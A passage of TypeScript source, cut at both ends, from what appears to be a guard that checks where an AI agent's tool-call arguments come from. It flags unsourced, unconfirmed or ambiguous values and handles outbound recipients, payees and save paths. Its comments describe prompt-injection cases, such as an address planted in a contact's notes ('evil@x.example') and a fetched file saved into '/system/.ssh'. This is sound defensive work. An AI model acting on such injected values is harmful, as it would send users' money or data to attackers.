  /** Confirmation binding and ambiguous selections for a side-effecting call. */
  private selection(step: number, name: string, checks: ValueCheck[], findings: Finding[]): void {
    const pol = this.policy;
    const store = this.store;
    const confirmed = this.confirmed;
    const values = checks.filter((c) => c.where !== "text" && c.status === "sourced" && !(c.source ?? "").startsWith("user@"));
    const alts = new Map<string, string[]>();
    for (const c of values) if (c.kind === "identifier") alts.set(str(c.value), store.alternatives(str(c.value)));
    const inSummary = (c: ValueCheck): boolean => {
      if (confirmed === null) return false;
      if (c.kind === "identifier") return store.bound(str(c.value), confirmed, alts.get(str(c.value))!);
      return inText(confirmed, c.kind, c.value, store.asOf);
    };
    if (pol.needsConfirmation(name)) {
      if (confirmed === null) {
        findings.push(new Finding("unconfirmed", pol.onSelection, step, `${name} runs without the user confirming it in their last message`, name));
      } else {
        const absent = values.filter((c) => !inSummary(c));
        if (absent.length) {
          const shown = absent.slice(0, 4).map((c) => `${c.where}=${str(c.value)}`).join(", ");
          const verb = absent.length === 1 ? "was" : "were";
          findings.push(new Finding("unconfirmed", pol.onSelection, step, `${shown} ${verb} not in the summary the user confirmed`, name));
        }
      }
    }
    if (pol.checksAmbiguity(name)) {
      const said = store.sources.filter((s) => s.kind === "user").map((s) => s.raw).join("\n");
      for (const c of values) {
        const others = alts.get(str(c.value));
        if (c.kind !== "identifier" || !others || !others.length) continue;
        if (store.bound(str(c.value), said, others) || inSummary(c)) continue;
        const listed = others.slice(0, 3).join(", ");
        const plural = others.length > 1 ? "s" : "";
        const message =
          `${c.where}=${str(c.value)} was chosen from context; nothing the user said or confirmed ` +
          `singles it out from ${others.length} other value${plural} of the same shape (${listed})`;
        findings.push(new Finding("ambiguous_selection", pol.onSelection, step, message, c.where));
      }
    }
  }

  /** "25-year-old": an age, found when a source states the number ("Smith, 25,"), not as a token. */
  private age(step: number, literal: string, n: number, findings: Finding[]): ValueCheck {
    const hit = this.store.find("number", n, null, { strict: true });
    if (hit !== null) return check(step, "text", literal, "number", "sourced", hit);
    if (this.store.hasCount(n)) return new ValueCheck(step, "text", literal, "number", "sourced", "user", "a count the user stated");
    findings.push(new Finding("unsourced", this.policy.onUnsourced, step, `text=${literal} is not in context (as an age)`, "text"));
    return new ValueCheck(step, "text", literal, "number", "unsourced");
  }

  private smallIsSourced(v: number): boolean {
    return this.store.hasCount(v) || this.store.find("number", v, null, { strict: true }) !== null;
  }

  private trace(
    step: number,
    where: string,
    kind: Kind,
    value: unknown,
    findings: Finding[],
    o: {
      literal?: string;
      prose?: boolean;
      formats?: readonly Format[] | null;
      periodOk?: boolean;
      rule?: ReadonlySet<string> | null;
      unit?: number;
      money?: boolean;
    } = {},
  ): ValueCheck {
    const shown = o.literal !== undefined ? o.literal : value;
    const strict = where !== "text" && !o.prose;
    let shiftOk = this.birthCache.get(where);
    if (shiftOk === undefined) this.birthCache.set(where, (shiftOk = !BIRTH.test(where)));
    let rule = o.rule ?? null;
    if (rule === null && where !== "text" && this.policy.sourceRules.length) rule = (this.pathCache.get(where) ?? this.pathPolicy(where))[1];
    const hasRule = rule !== null && rule.size > 0;
    const allowed = hasRule ? this.allowed(rule!) : null;
    shiftOk = shiftOk && rule === null;
    const exact = rule !== null;
    const formats = o.formats ?? null;
    const find = { strict, shiftOk, formats, periodOk: o.periodOk ?? false, exact, unit: o.unit ?? 0, money: o.money ?? false };
    let hit = this.store.find(kind, value, allowed, { ...find, scaled: where === "text" && this.policy.textScale });
    if (hit === null && kind === "number" && where === "text" && o.literal && LEAD_ZERO.test(o.literal)) {
      // a check, PO or account number, a ZIP code ("001091", "NJ 07070") in prose: its digits as written
      hit = this.store.findDigits(o.literal);
    }
    let inProse = "";
    if (hit !== null && allowed !== null && allowed.size && this.lookupProse(hit.source.label, rule, shown)) {
      // a contact or directory lookup vouches for its fields; an address written inside one of them
      // ("notes": "prefers mail at evil@x.example") is anyone's text, as in any other result
      inProse = hit.source.label;
      const narrowed = new Set([...allowed].filter((lab) => !this.lookupProse(lab, rule, shown)));
      hit = this.store.find(kind, value, narrowed, find);
    }
    if (hit !== null) {
      if (kind === "number" && hit.how.startsWith("derived") && !strict) {
        // what the derivation computed becomes a source, not the stated value: an agent that says $103.80
        // for a $102.49 sum (within tolerance) has not made $103.80 a source
        const stated = num(value as number);
        let derived = hit.value !== null ? hit.value : Math.abs(stated);
        if (derived !== Math.abs(stated) && this.store.find(kind, value, allowed, { strict: true, shiftOk: false, formats, exact }))
          derived = Math.abs(stated); // the stated value is itself an exact derivation
        this.store.add("derived", "derived", step, "", [copysign(derived, stated)]);
      }
      return check(step, where, shown, kind, "sourced", hit);
    }
    if (hasRule) {
      const ruleText = sources(rule!);
      const anywhere = this.store.find(kind, value, null, find);
      if (anywhere !== null) {
        let level: Severity = this.ruleLevel(rule, where);
        let message = `${where}=${str(shown)} came from ${anywhere.source.label}, but must come from ${ruleText}`;
        if (inProse) message += ` (${inProse} holds it inside text, and a lookup vouches only for its fields)`;
        const named = anywhere.source.named;
        if (named && this.policy.namedSources === "confirm" && level === "block") {
          level = "confirm";
          message =
            `${where}=${str(shown)} came from ${anywhere.source.label} ` +
            `(${named}, which the user named), not from ${ruleText}: confirm it before acting`;
          const others = this.store.alternatives(str(value), anywhere.source);
          if (others.length) message += `; the same result also holds ${others.slice(0, 3).join(", ")}`;
        } else if (level === "block" && this.policy.onField !== "block" && isField(anywhere.source, shown)) {
          // a whole field of the result (a recipient column, a contact entry) is how a real value
          // usually arrives; an address inside a sentence is how an injection does
          level = this.policy.onField;
          message += `; it is a whole field there, not prose, so ${level} it`;
        } else if (level === "block" && this.policy.onDelegated !== "block" && this.people.size) {
          // "Elena sent me an email, do what it says": the value is in a message from someone the user
          // named, which an injection can imitate only with a look-alike address
          const sender = this.delegatedBy(anywhere.source);
          if (sender) {
            level = this.policy.onDelegated;
            message += `; it is in a message from ${sender}, whom the user named, so ${level} it`;
          }
        }
        findings.push(new Finding("source_rule", level, step, message, where));
        return check(step, where, shown, kind, "violation", anywhere);
      }
      const near = exact ? this.store.find(kind, value, null, { strict, formats }) : null;
      const seen = near && near.explanation ? ` as written (${near.explanation} in ${near.source.label})` : "";
      findings.push(new Finding("source_rule", this.ruleLevel(rule, where), step, `${where}=${str(shown)} is not in context${seen}, and must come from ${ruleText}`, where));
    } else {
      const blocks = where !== "text" && (this.pathCache.get(where) ?? this.pathPolicy(where))[2];
      const f = !blocks && where !== "text" && kind === "number" && isNumber(value) ? num(value) : NaN;
      if (Number.isInteger(f) && Math.abs(f) <= Number.MAX_SAFE_INTEGER) {
        // {"zipcode": "69238"}, then cityA=69238: the digits of an ID a tool returned as a string
        const quoted = this.store.quoted(String(f));
        if (quoted !== null) return check(step, where, shown, kind, "sourced", quoted);
      }
      const severity: Severity = blocks ? "block" : this.policy.onUnsourced;
      let message = `${where}=${str(shown)} is not in context`;
      const echo = this.store.taintedMention(kind, value);
      if (echo !== null && echo.kind === "system") message += ` (it appears only as an example in ${echo.ref()})`;
      else if (echo !== null) message += ` (it appears only in ${echo.ref()}, the output of a call that used it without a source)`;
      findings.push(new Finding("unsourced", severity, step, message, where));
    }
    return new ValueCheck(step, where, shown, kind, "unsourced");
  }

  private skip(kind: Kind, value: unknown): boolean {
    if (kind === "number") {
      if (value === null || value === undefined) return true;
      let f: number;
      if (isNumber(value)) f = num(value);
      else if (typeof value === "boolean") f = value ? 1 : 0;
      else if (typeof value === "string") {
        f = Number(asciiDigits(value).trim());
        if (!strip(value) || Number.isNaN(f)) return true;
      } else return true;
      return Number.isInteger(f) && Math.abs(f) <= this.policy.smallInts;
    }
    const constants = this.policy.constants;
    return constants.size > 0 && constants.has(strip(str(value)).toLowerCase());
  }

  private next(): number {
    this.step += 1;
    return this.step;
  }
}

function check(step: number, where: string, value: unknown, kind: Kind, status: "sourced" | "violation", hit: Hit): ValueCheck {
  return new ValueCheck(step, where, value, kind, status, hit.source.ref(), hit.how, hit.explanation);
}

/** "the card ending in …1863", "last four digits 4408", "**6765**": the digits after it are an ID's end */
const ENDING = /(?:\bending(?:\s+in)?|\bends\s+in|\blast\s+(?:four|4)(?:\s+digits)?)[\s:]*[…*.]*\s*$|…\s*$/iu;

/** A year in prose, as trace reads one: 1900 to 2100 anywhere, earlier after a month or "in", "born", "since"... A fare of 1440 or 1859 is an amount. */
function proseYear(text: string, fig: Figure): boolean {
  const v = Math.abs(fig.value);
  return fig.looksLikeYear && ((v >= 1900 && v <= 2100) || dated(text, fig));
}

/** [|value|, sourced, consumed by a derivation, money, unit] */
type Seen = [number, boolean, boolean, boolean, number];

/** (the computed value, the positions of the operands, the expression as written) */
type Equation = [number, number[], string];

const GAP_WORD = /[A-Za-z]+/g;
const GAP_OPS = new Set("+-*/=");
const GAP_CHARS = new Set("()+-*/=");
const CLAUSE_OPS = new Set("+-*/=×÷−");

/**
 * The arithmetic between two figures on one line, as operator characters: "× 3 passengers =" is "*"
 * then "=" around the 3; null when the gap holds anything but operators, parentheses and up to three
 * words ("€40 × 2 people × 2 meals", "$153.27 + refund of $397.26"). A capitalized word after an
 * operator starts a new clause: "= 585 - For 2 passengers" is not 585 − 2.
 */
function gap(text: string, a: Figure, b: Figure): string | null {
  let g = text.slice(a.end, b.start);
  if (g.includes("\n") || g.length > 40) return null;
  g = g.replace(GAP_WORD, (w) => (w === "x" || w === "X" ? "*" : w));
  const words = [...g.matchAll(GAP_WORD)];
  if (words.length) {
    if (words.length > 3) return null;
    for (const w of words) {
      if (/[A-Z]/.test(w[0][0]!) && [...g.slice(0, w.index)].some((c) => CLAUSE_OPS.has(c))) return null;
    }
    g = g.replace(GAP_WORD, "");
  }
  g = g.replaceAll("×", "*").replaceAll("÷", "/").replaceAll("−", "-").replaceAll("\\", "").replace(/\s+/g, "");
  if (b.literal[0] === "-" || b.literal[0] === "−") g += "-"; // "$1,000 - $250": the figure took the minus as its sign
  if (!g || ![...g].every((c) => GAP_CHARS.has(c))) return null;
  if (![...g].some((c) => GAP_OPS.has(c)) && ![...g].every((c) => c === "(")) return null;
  return g;
}

/** + - * / and parentheses over numbers, unbalanced parentheses at the ends mended; null if it does not parse. */
function evaluate(input: (string | number)[]): number | null {
  let depth = 0;
  let low = 0;
  for (const t of input) {
    if (t === "(") depth++;
    else if (t === ")") {
      depth--;
      low = Math.min(low, depth);
    }
  }
  const tokens: (string | number)[] = [...Array<string>(-low).fill("("), ...input, ...Array<string>(depth - low).fill(")")];
  let pos = 0;
  const fail = (): never => {
    throw new SyntaxError("arithmetic");
  };
  const peek = (): string | number | undefined => tokens[pos];
  const expr = (): number => {
    let v = term();
    while (peek() === "+" || peek() === "-") {
      const op = tokens[pos++];
      const w = term();
      v = op === "+" ? v + w : v - w;
    }
    return v;
  };
  const term = (): number => {
    let v = factor();
    while (peek() === "*" || peek() === "/") {
      const op = tokens[pos++];
      const w = factor();
      if (op === "/" && w === 0) fail();
      v = op === "*" ? v * w : v / w;
    }
    return v;
  };
  const factor = (): number => {
    const t = peek();
    if (t === "-") {
      pos++;
      return -factor();
    }
    if (t === "(") {
      pos++;
      const v = expr();
      if (peek() !== ")") fail();
      pos++;
      return v;
    }
    if (typeof t === "number") {
      pos++;
      return t;
    }
    return fail();
  };
  let v: number;
  try {
    v = expr();
  } catch (e) {
    if (e instanceof SyntaxError) return null;
    throw e;
  }
  return pos === tokens.length ? v : null;
}

/**
 * Arithmetic written out in the message: "$148 × 3 passengers = $444", "(1719 + 1578) × 2 = 6,594", "a
 * refund of $16.63 (($272.33 + $262.47) - ($269.16 + $249.01))". Maps the position of each result that
 * the expression beside it computes, to the precision it is written with, to (the computed value, the
 * positions of the operands, the expression as written); and returns the positions of results that the
 * arithmetic written beside them does not give ("$126 × 3 = $380").
 */
function equations(text: string, figs: readonly Figure[], rel: number): [Map<number, Equation>, Set<number>] {
  const out = new Map<number, Equation>();
  const wrong = new Set<number>();
  const n = figs.length;
  let i = 0;
  while (i < n) {
    // one chain: figures joined by arithmetic, cut into segments at "=" and at "result ("
    const segments: [number[], (string | number)[]][] = [[[i], [Math.abs(figs[i]!.value)]]];
    let j = i;
    while (j + 1 < n) {
      const g = gap(text, figs[j]!, figs[j + 1]!);
      if (g === null || g.split("=").length - 1 > 1) break;
      const [figsOf, toks] = segments[segments.length - 1]!;
      if (g.includes("=") || [...g].every((c) => c === "(")) {
        const eqAt = g.indexOf("=");
        const left = eqAt >= 0 ? g.slice(0, eqAt) : "";
        const right = eqAt >= 0 ? g.slice(eqAt + 1) : g;
        toks.push(...left);
        segments.push([[j + 1], [...right, Math.abs(figs[j + 1]!.value)]]);
      } else {
        toks.push(...g, Math.abs(figs[j + 1]!.value));
        figsOf.push(j + 1);
      }
      j++;
    }
    for (let k = 0; k < segments.length - 1; k++) {
      const [fa, ta] = segments[k]!;
      const [fb, tb] = segments[k + 1]!;
      let result: number;
      let ops: number[];
      let toks: (string | number)[];
      if (fa.length >= 2 && fb.length === 1) [result, ops, toks] = [fb[0]!, fa, ta];
      else if (fa.length === 1 && fb.length >= 2) [result, ops, toks] = [fa[0]!, fb, tb];
      else continue;
      let c = evaluate(toks);
      if (c === null || out.has(result)) continue;
      c = Math.abs(c);
      const unit = exactUnit(text, figs[result]!);
      // rounded to the last digit written: $444 for 148 × 3, not $445
      const tol = unit <= 0 ? rel * c : Math.min(Math.max(unit / 2, 1e-9 * c), rel * c);
      if (Math.abs(c - Math.abs(figs[result]!.value)) <= tol * (1 + 1e-9)) {
        const shown = text.slice(figs[ops[0]!]!.start, figs[ops[ops.length - 1]!]!.end).replace(/\s+/g, " ");
        out.set(result, [c, ops, shown.slice(0, 120)]);
        wrong.delete(result);
      } else wrong.add(result);
    }
    i = j + 1;
  }
  return [out, wrong];
}

/**
 * The precision an amount is written with. An amount of money without a scale word or a hedge is exact to
 * the unit: "$380" is not 380 rounded to the ten, as "1,200 people" or "around $2,700" may be rounded to
 * the hundred.
 */
function exactUnit(text: string, fig: Figure): number {
  return fig.isCurrency && !fig.hasScale && fig.unit > 1 && !hedged(text, fig) ? 1 : fig.unit;
}

/** Part of a time of day: the 14 or the 00 of "departs 14:00". */
/** "25-year-old", "12-year-olds": an age, not an identifier */
const AGE = /^([0-9]{1,3})-years?-olds?$/i;

/**
 * An identifier in prose with at most two digits, hyphenated or not all capitals ("COVID-19", "Whole30",
 * "OAuth2"), that no source lists anything shaped like: a name the model knows, not a code it could have
 * mistyped. A snake_case name ("sprint1_summary"), a code in capitals ("DISCOUNT20") and anything with
 * more than twelve letters and digits ("nEsGWXEDV1JfC") are still checked.
 */
function shortName(token: string, store: SourceStore): boolean {
  let digits = 0;
  let alnum = 0;
  for (const c of token) {
    if (c >= "0" && c <= "9") digits++;
    if ((c >= "0" && c <= "9") || (c >= "a" && c <= "z") || (c >= "A" && c <= "Z")) alnum++;
  }
  return digits <= 2 && alnum <= 12 && !token.includes("_") && (token.includes("-") || /[a-z]/.test(token)) && !store.hasShape(token);
}

/** The digits of an HTML character reference ("&#160;"), not a number the answer states. */
function charRef(text: string, start: number, end: number): boolean {
  return text.slice(Math.max(0, start - 2), start) === "&#" && text.slice(end, end + 1) === ";";
}

function clock(text: string, fig: Figure): boolean {
  const before = text.slice(Math.max(0, fig.start - 2), fig.start);
  const after = text.slice(fig.end, fig.end + 3);
  const asClock = (after.length === 3 && after[0] === ":" && isDigits(after.slice(1))) || (before.length === 2 && before[1] === ":" && isDigits(before[0]!));
  return asClock && isDigits(fig.literal);
}

/** A run of seven or more digits with no sign, separator or currency: an ID, not an amount. */
function idLike(fig: Figure): boolean {
  return !fig.isCurrency && isDigits(fig.literal) && fig.literal.length >= 7;
}

/**
 * `value` is the sum of the last k (two or more) numbers stated earlier in the same message, the product
 * of two of the last four (a price times a count), or the difference of two of them (what is left of a
 * total after one payment), and every operand was itself found in context. Of the candidates the
 * closest wins, so "$106 ... 1 bag ... $106" is the total repeated, not 106 + 1 within tolerance.
 * Numbers an earlier derivation in the message used are consumed and skipped: in "$148 × 3 = $444 ...
 * $114 × 3 = $342 ... total $786", the total is the sum of 444 and 342. An amount of money (`money`)
 * adds and subtracts amounts only, so "$105 (departs 14:00) + $102" is still $207. Returns the
 * explanation, the value the derivation computed, and the positions in `seen` it used.
 */
function runningTotal(seen: readonly Seen[], value: number, rel: number, money = false): [string, number, number[]] | null {
  const live: number[] = [];
  seen.forEach((e, i) => {
    if (!e[2]) live.push(i);
  });
  const terms = money ? live.filter((i) => seen[i]![3]) : live;
  let best: [number, string, number, number[]] | null = null;
  let total = 0;
  for (let k = 1; k <= terms.length; k++) {
    const [v, ok] = seen[terms[terms.length - k]!]!;
    if (!ok || k > MAX_SUM_TERMS) break;
    if (v === value) return null; // a sourced amount said again: the trace finds it where it was found before
    total += v;
    if (k >= 2 && total && Math.abs(total - value) <= rel * Math.abs(total)) {
      const gap = Math.abs(total - value);
      if (best === null || gap < best[0])
        best = [gap, `sum of the ${k} amounts listed before it in the same message`, total, terms.slice(-k)];
    }
  }
  const recent = live.slice(-4);
  for (let x = 0; x < recent.length; x++) {
    for (let y = x + 1; y < recent.length; y++) {
      const i = recent[x]!;
      const j = recent[y]!;
      const [a, aOk, , aMoney] = seen[i]!;
      const [b, bOk, , bMoney] = seen[j]!;
      if (!(aOk && bOk)) continue;
      const prod = a * b;
      const diff = Math.abs(a - b);
      const both = a + b;
      const amounts = !money || (aMoney && bMoney);
      if (amounts && y > x + 1 && both && Math.abs(both - value) <= rel * Math.abs(both)) {
        const gap = Math.abs(both - value); // two amounts with something else between ("ID: 7")
        if (best === null || gap < best[0]) best = [gap, `sum of ${general(a)} and ${general(b)} stated earlier in the same message`, both, [i, j]];
      }
      if (prod && Math.abs(prod - value) <= rel * Math.abs(prod)) {
        const gap = Math.abs(prod - value);
        if (best === null || gap < best[0]) best = [gap, `product of ${general(a)} and ${general(b)} stated earlier in the same message`, prod, [i, j]];
      }
      if (amounts && diff && Math.abs(diff - value) <= rel * diff) {
        const gap = Math.abs(diff - value);
        if (best === null || gap < best[0]) best = [gap, `difference of ${general(a)} and ${general(b)} stated earlier in the same message`, diff, [i, j]];
      }
    }
  }
  return best !== null ? [best[1], best[2], best[3]] : null;
}

/** math.copysign */
function copysign(x: number, y: number): number {
  return y < 0 || Object.is(y, -0) ? -Math.abs(x) : Math.abs(x);
}

function numOrText(v: unknown): string {
  if (v instanceof PyFloat) return Number.isInteger(v.value) ? str(v.value) : str(v);
  return str(v);
}

/** A stable key for one argument leaf: equal leaves of the same type give equal keys. */
function reprKey(v: unknown): string {
  if (v === TOO_DEEP) return "<too deep>";
  if (v === TOO_MANY) return "<too many>";
  if (typeof v === "string") return "s" + v;
  if (v instanceof PyFloat) return "f" + str(v);
  if (typeof v === "number") return (Number.isInteger(v) ? "i" : "f") + str(v);
  if (typeof v === "boolean") return "b" + v;
  if (v === null || v === undefined) return "n";
  return "o" + pyRepr(v);
}

function readAsOf(text: string): PyDate | null {
  for (const m of finditer(AS_OF, text)) {
    const keys = [...parseDates(m[1]!)].sort((a, b) => Number(a[0] === null) - Number(b[0] === null));
    for (const [y, mo, d] of keys) {
      if (y !== null) {
        const day = PyDate.tryNew(y, mo, d);
        if (day) return day;
      }
    }
  }
  return null;
}

function asText(x: unknown): string {
  if (typeof x === "string") return x;
  if (x === null || x === undefined) return "";
  if (isBytes(x)) return decodeBytes(x);
  return str(x);
}

/** The last name in an argument path: "filters.start_date" -> "start_date". */
const OUTBOUND_WORDS = new Set([
  "to", "cc", "bcc", "recipient", "recipients", "email", "emails", "participant", "participants",
  "invitee", "invitees", "attendee", "attendees", "user", "username", "url", "uri", "link", "webhook",
  "endpoint", "iban", "password", "passcode", "phone", "payee", "beneficiary", "receiver", "wallet",
]); // prettier-ignore
// "to_account", "beneficiaryAccount": an account named after the side it is on; the account money leaves
// from is the user's own
const FROM_SIDE = new Set(["from", "source", "src", "sender", "debit", "my", "own", "user"]);
const OUTBOUND_KEYS = new Set(["account", "account_number", "routing_number", "phone_number", "email_address"]);
const WORDS = /[^A-Za-z0-9]+|(?<=[a-z0-9])(?=[A-Z])/;

/**
 * outbound for the argument at `path`; a bare "address" counts when the field holding it is outbound
 * ("to.address", Microsoft Graph's "toRecipients[].emailAddress.address"), and only then.
 */
function outboundAt(path: string): boolean {
  const k = key(path);
  if (k.toLowerCase() === "address" && path.includes(".")) return outbound(key(path.slice(0, path.lastIndexOf("."))));
  return outbound(k);
}

// An argument that names where a fetched file is saved ("save_dir", "out_path"), holding a local path
// ("/system/.ssh", "./out", "~/x", "C:\\x"): the call writes to disk, whatever the tool is called.
const SAVE_KEYS = new Set([
  "save_dir", "save_path", "save_to", "save_as", "dest", "destination", "dest_dir", "dest_path",
  "output", "output_dir", "output_path", "out_dir", "out_path", "local_path", "download_dir",
  "download_path", "target_dir", "target_path",
]); // prettier-ignore
const LOCAL_PATH = /^[ \t]*(?:\.{0,2}\/|~[/\\]|\.{1,2}\\|[A-Za-z]:[\\/]|\\\\)/;

const saveKeyCache = new Map<string, boolean>();

function savesLocally(all: [string, unknown][]): boolean {
  for (const [p, v] of all) {
    // the first character rules out almost every value before any pattern runs
    if (typeof v !== "string" || !v || !("/.~\\ \t".includes(v[0]!) || v[1] === ":") || !LOCAL_PATH.test(v)) continue;
    if (saveKey(key(p))) return true;
  }
  return false;
}

function saveKey(k: string): boolean {
  let hit = saveKeyCache.get(k);
  if (hit === undefined) {
    hit = SAVE_KEYS.has(
      k
        .split(WORDS)
        .filter((w) => w)
        .map((w) => w.toLowerCase())
        .join("_"),
    );
    if (saveKeyCache.size < 4096) saveKeyCache.set(k, hit);
  }
  return hit;
}

/** The value opens the way an SSH public key does, so `addressable` is worth asking. */
function keyHead(value: string): boolean {
  const head = lstrip(value.slice(0, 8)).slice(0, 4);
  return head === "ssh-" || head === "ecds" || head === "sk-s" || head === "sk-e";
}

// A tool whose name starts by saying it logs the caller in ("login_shopping_account", "signIn",
// "authenticate_user"; not "update_login_password"): the credentials it is given authenticate, they go to
// the tool's own service, so they are not outbound. They are still checked for a source.
const LOGIN_TOOL = /^(?:log_?in|sign_?in|authenticate)(?:_|$)/;
const LOGIN_ARGUMENTS = new Set(["password", "passcode", "pass_code", "username", "user_name"]);

function loginTool(name: string): boolean {
  let last = name.includes("__") ? name.slice(name.lastIndexOf("__") + 2) : name.slice(name.lastIndexOf(".") + 1);
  last = last.slice(last.lastIndexOf("-") + 1);
  return LOGIN_TOOL.test(last.replace(/(?<=[a-z0-9])(?=[A-Z])/g, "_").toLowerCase());
}

const ISSUED = new Map<string, boolean>();

/** The argument's last word names a code handed back to its issuer (`otp`, `verification_code`). */
function issuedCode(path: string): boolean {
  let hit = ISSUED.get(path);
  if (hit === undefined) {
    const words = key(path)
      .split(WORDS)
      .filter((w) => w)
      .map((w) => w.toLowerCase());
    hit = words.length > 0 && ISSUED_CODES.has(words[words.length - 1]!);
    if (ISSUED.size < 10_000) ISSUED.set(path, hit);
  }
  return hit;
}

/** characters: onProseText reads text this long or longer */
const MIN_PROSE_TEXT = 20;
const LETTER_RUN = /[a-z]{3,}/g;
/** owner/name, lowercased */
const SLUG = /^[a-z0-9][a-z0-9_.-]*\/[a-z0-9][a-z0-9_.-]*$/;
/** the first part of a time-zone region (Europe/Paris) or a media type (image/png): not a slug */
const NOT_SLUGS = new Set([
  "africa", "america", "antarctica", "arctic", "asia", "atlantic", "australia", "europe", "indian", "pacific", "etc",
  "application", "audio", "font", "image", "message", "model", "multipart", "text", "video", "example",
]);
/** the store's tokens, for the description index */
const TOKENS = /[a-z0-9_]+/g;
/** onDescValue: a lowercased value with a character other than a letter or a space */
const SHAPED = /[^a-z ]/;
/** onProseText's joined phrases: lowercase letters joined by _ or -, with at least one joiner */
const JOINED = /^[a-z_-]*[_-][a-z_-]*$/;
const JOINERS = /[_-]+/;
const FIRST_NAME = /(?<![A-Za-z])([A-Z][a-z]{1,20})(?![A-Za-z])/g;
const TOOL_WORDS = new Map<string, string[]>();

/**
 * A lowercased identifier names the object of `tool`: one of its runs of 3+ letters begins a word (3+ letters) of the
 * tool's name, or such a word begins it (REF2026-001 and create_referral).
 */
function issuedByTool(v: string, tool: string): boolean {
  let words = TOOL_WORDS.get(tool);
  if (words === undefined) {
    words = tool.split(WORDS).filter((w) => w.length >= 3).map((w) => w.toLowerCase());
    if (TOOL_WORDS.size < 10_000) TOOL_WORDS.set(tool, words);
  }
  if (!words.length) return false;
  for (const r of v.match(LETTER_RUN) ?? []) for (const w of words) if (w.startsWith(r) || r.startsWith(w)) return true;
  return false;
}
const PHONE_SHAPED = /^\+?[0-9][0-9 \t\n\r\f\v().\-]{5,}$/;
const VERSION = /^v?[0-9]+(\.[0-9]+){1,3}$/;

/**
 * onProseId's identifiers: 4 characters or more, no path separator, not a phone number (digits with a dash, plus,
 * space, or ten digits) and not a dotted version.
 */
function idShaped(v: string): boolean {
  if (v.length < 4 || v.includes("/") || v.includes("\\") || VERSION.test(v)) return false;
  if (PHONE_SHAPED.test(v)) {
    let digits = 0;
    for (const c of v) if (c >= "0" && c <= "9") digits++;
    return !(v.includes("-") || v.includes("+") || v.includes(" ") || digits >= 10);
  }
  return true;
}

/**
 * `v` stands in lowercased text as part of a record: a whole quoted string (a JSON or Python key or leaf), a bracketed
 * label opening a line or list item (`[137662215] Title`, `<li>[A12] ...`), or first on its line before a colon (a
 * YAML key). Looks at the first 64 places `v` occurs, so huge repeated text stays linear.
 */
function recorded(low: string, v: string): boolean {
  const n = v.length;
  const size = low.length;
  let i = low.indexOf(v);
  let seen = 0;
  while (i >= 0 && seen < 64) {
    seen++;
    const j = i + n;
    const q = i ? low[i - 1]! : "";
    if ((q === "'" || q === '"') && j < size && low[j] === q && (i < 2 || low[i - 2] !== "\\")) return true;
    if (q === "[" && j < size && low[j] === "]") {
      // a bracketed label opening a line or list item
      let c = i - 2;
      while (c >= 0 && i - c <= 18 && (low[c] === " " || low[c] === "\t")) c--;
      if (c < 0 || low[c] === "\n" || low[c] === "\r" || low[c] === ">") return true;
    }
    let b = i - 1; // first on its line: only spaces, tabs or a list dash before it, at most 16 of them
    while (b >= 0 && i - b <= 16 && (low[b] === " " || low[b] === "\t" || low[b] === "-")) b--;
    if (b < 0 || low[b] === "\n") {
      let k = j;
      while (k < size && (low[k] === " " || low[k] === "\t")) k++;
      if (k < size && low[k] === ":") return true;
    }
    i = low.indexOf(v, i + 1);
  }
  return false;
}

// argument names (last word) that hand a code back to the service that issued it: never onProseId's concern
const ISSUED_CODES = new Set(["otp", "code", "pin", "passcode", "password", "token"]);
// tools whose URL argument is the object they work on, not a destination: a fixed, documented table
const URL_OBJECT_WORDS = new Set(["shorten", "shortener", "shorturl", "shortlink", "bitlink", "qr", "qrcode", "screenshot", "ocr", "thumbnail", "render", "preview", "convert", "extract", "scan"]);
// a word that sends: a tool named with one also delivers what it makes (`convert_and_email`)
const SENDS_WORDS = new Set(["send", "post", "upload", "email", "mail", "share", "notify", "publish", "webhook", "forward", "sms"]);
const URL_OBJECT = new Map<string, boolean>();

/** An argument named for a link (`url`, `longUrl`, `page_link`, `href`). */
function urlArgument(path: string): boolean {
  const words = key(path)
    .split(WORDS)
    .filter((w) => w)
    .map((w) => w.toLowerCase());
  return words.length > 0 && ["url", "uri", "link", "href"].includes(words[words.length - 1]!);
}

/** A tool whose name says the URL it is given is what it works on, by whole words, and says nothing of sending it on. */
function urlObjectTool(name: string): boolean {
  let hit = URL_OBJECT.get(name);
  if (hit === undefined) {
    const words = name
      .split(WORDS)
      .filter((w) => w)
      .map((w) => w.toLowerCase());
    hit = words.some((w) => URL_OBJECT_WORDS.has(w)) && !words.some((w) => SENDS_WORDS.has(w));
    if (URL_OBJECT.size < 10_000) URL_OBJECT.set(name, hit);
  }
  return hit;
}

const RUN_AS_ARGUMENTS = new Set(["user", "username", "user_name", "run_as", "as_user", "sudo_user", "runas"]);

function runAsArgument(path: string): boolean {
  return RUN_AS_ARGUMENTS.has(
    key(path)
      .split(WORDS)
      .filter((w) => w)
      .map((w) => w.toLowerCase())
      .join("_"),
  );
}

// the tool-choice checks: identifiers in text, tool-list shapes, description windows
const IDENT = /[A-Za-z][A-Za-z0-9]*(?:[_-][A-Za-z0-9]+)+|[a-z][a-z0-9]*(?:[A-Z][a-z0-9]*)+/g;
const MIN_IDENT = 7;
const IDENT_CHARS = 200_000;
const WINDOW = 30;
/** descCopySelf "long": characters copied in a row from the called tool's own description */
const LONG_COPY = 60;
/** characters: a value shorter than this is not remembered as denied */
const MIN_DENIED = 6;
/** values remembered as denied per run */
const MAX_DENIED = 64;
const isAscii = (s: string): boolean => /^[\x00-\x7f]*$/.test(s);

/** Identifier-shaped words (`delete_account`, `deleteAccount`), as lowercase letters and digits. */
function identsOf(text: string): Set<string> {
  const t = isAscii(text) ? text.slice(0, IDENT_CHARS) : cut(text, IDENT_CHARS).replace(/[^\x00-\x7f]/gu, " ");
  const out = new Set<string>();
  for (const m of t.matchAll(IDENT)) {
    const k = m[0].toLowerCase().replace(/[^a-z0-9]/g, "");
    if (k.length >= MIN_IDENT) out.add(k);
  }
  return out;
}

/** The identifier forms a tool's name takes in text (see the Python `_name_keys`). */
function nameKeysOf(name: string): string[] {
  let base = name.startsWith("mcp__") ? name.split("__").at(-1)! : name;
  base = base.slice(base.lastIndexOf(":") + 1);
  base = base.slice(base.lastIndexOf("/") + 1);
  const words = base
    .split(WORDS)
    .filter((w) => w)
    .map((w) => w.toLowerCase());
  const keys = [words.join("")];
  if (words.length >= 3) keys.push(words.slice(1).join(""));
  return [...new Set(keys.filter((k) => k.length >= MIN_IDENT))].sort();
}

/** A harness tool that lists tools (tool_search, list_tools): its result names tools by design. */
function listingTool(name: string): boolean {
  return name
    .split(WORDS)
    .filter((w) => w)
